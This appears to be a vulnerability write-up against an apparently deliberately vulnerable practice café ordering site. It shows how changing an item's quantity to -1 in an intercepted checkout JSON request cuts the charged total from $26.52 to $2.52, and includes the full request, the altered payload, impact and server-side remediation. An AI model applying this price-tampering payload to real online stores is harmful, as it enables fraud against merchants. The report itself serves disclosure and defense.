## Title
Hacker Café - Negative Item Quantity in Checkout Payload Allows Order Total Reduction

## Description
**Affected URL:** https://upserve.pwnedbox.site/index.php?action=place-order (initiated from https://upserve.pwnedbox.site/index.php?action=checkout)

A business logic vulnerability exists in the order placement endpoint (`/index.php?action=place-order`) on `upserve.pwnedbox.site`. When a user places an order at checkout, the frontend submits the full `order.charges.items` JSON array—including each item's `price` and `quantity`—to the backend. Because the server fails to validate that item quantities are positive integers (`quantity >= 1`), an attacker can intercept the JSON payload and modify a second item's `quantity` from `1` to `-1`, generating a negative line-item charge (`-$12.00`) that offsets the cost of the primary item (`$12.50`) and reduces the final charged total from `$26.52` to `$2.52`.

## Steps to Reproduce
1. Log in to `https://upserve.pwnedbox.site/` and add two items to the cart (e.g., **Classic Cheeseburger** at `$12.50` and **ChickenBurger** at `$12.00`, totaling `$26.52` with `$2.02` tax).
2. Proceed to **Checkout** (`https://upserve.pwnedbox.site/index.php?action=checkout`), fill in the pickup details, click **Place order**, and intercept the `POST /index.php?action=place-order` JSON request in Burp Suite.
3. Locate the second item object (`ChickenBurger`) inside `order.charges.items` and change `"quantity": 1` to `"quantity": -1`, then forward the request.
4. Observe the order confirmation screen (`hacker-cafe-77719`) confirming the payment method on file was charged only `$2.52` (`$12.50 - $12.00 + $2.02` tax).

## POC (Proof of Concept)
**Target Endpoint:** `https://upserve.pwnedbox.site/index.php?action=place-order`

**Original HTTP Request:**
```http
POST /index.php?action=place-order HTTP/2
Host: upserve.pwnedbox.site
Content-Type: application/json

{
  "card_uuid": "a6cfd5f6-5845-4027-89e7-e07aa3946f60",
  "first_name": "jolly",
  "last_name": "newt",
  "email": "gt@test.com",
  "order": {
    "id": "519ed2cf-c9f0-4e3c-918c-4858de7133ba",
    "confirmation_code": "hacker-cafe-77719",
    "charges": {
      "items": [
        {
          "item_id": "ae9b12a1-35b1-430c-bace-49969c1366cd",
          "name": "Classic Cheeseburger",
          "price": 1250,
          "quantity": 1,
          "total": 1250
        },
        {
          "item_id": "c51a9cbb-9740-4772-8af7-c32440a5f847",
          "name": "ChickenBurger",
          "price": 1200,
          "quantity": 1,
          "total": 1200
        }
      ],
      "taxes": 202,
      "tip": { "amount": 0 },
      "delivery_fee": 0,
      "total": 2652
    }
  }
}
```

**Manipulated HTTP Request Snippet:**
```json
        {
          "item_id": "c51a9cbb-9740-4772-8af7-c32440a5f847",
          "name": "ChickenBurger",
          "price": 1200,
          "quantity": -1,
          "instructions": "",
          "total": 1200,
          "modifiers": [],
          "sides": []
        }
```

**Visual Evidence:**
- Checkout page (`upserve.pwnedbox.site/index.php?action=checkout`) displaying an order summary total of `$26.52` (`1× Classic Cheeseburger` + `1× ChickenBurger` + `$2.02` tax).
  <img width="1024" height="569" alt="image" src="https://github.com/user-attachments/assets/c9916f80-e84d-460e-8951-3866aaab95a2" /><br><br>

- Burp Suite intercept of `POST /index.php?action=place-order` modifying `"quantity": 1` to `"quantity": -1` for `ChickenBurger`.<br>
  <img width="445" height="410" alt="image" src="https://github.com/user-attachments/assets/e5656f2a-6f62-4556-99b5-b3642decc996" /><br><br>

- Order confirmation page (`hacker-cafe-77719`) confirming *"Your card ending in the payment method on file was charged $2.52"* with `-1× ChickenBurger @ $12.00` offsetting the `$12.50` Classic Cheeseburger.
  <img width="670" height="561" alt="Screenshot 2026-12-01 215358" src="https://github.com/user-attachments/assets/0d5baec7-d107-4ce0-881e-60a58bf93097" /><br>

## Impact
Because the backend calculates final payment charges using unvalidated client-supplied item quantities:
- **Direct Financial Loss:** Attackers can offset the cost of menu items using negative-quantity items in the same order, purchasing food for a fraction of its actual price (`$2.52` instead of `$26.52`).
- **POS & Kitchen Fulfillment Disruption:** Submitting negative quantities (`-1× ChickenBurger`) corrupts kitchen order tickets, inventory tracking, and point-of-sale accounting.

## Remediation
1. **Enforce Positive Integer Validation:** Validate every item's `quantity` strictly on the backend in `/index.php?action=place-order` to ensure `quantity` is a positive integer (`quantity >= 1`), rejecting `0` or negative values with a `400 Bad Request` response.
2. **Recalculate All Totals Server-Side:** Look up authoritative menu prices from the database using `item_id` and compute line-item subtotals, taxes, fees, and final payment charges exclusively on the server rather than trusting client-supplied `charges` JSON objects.
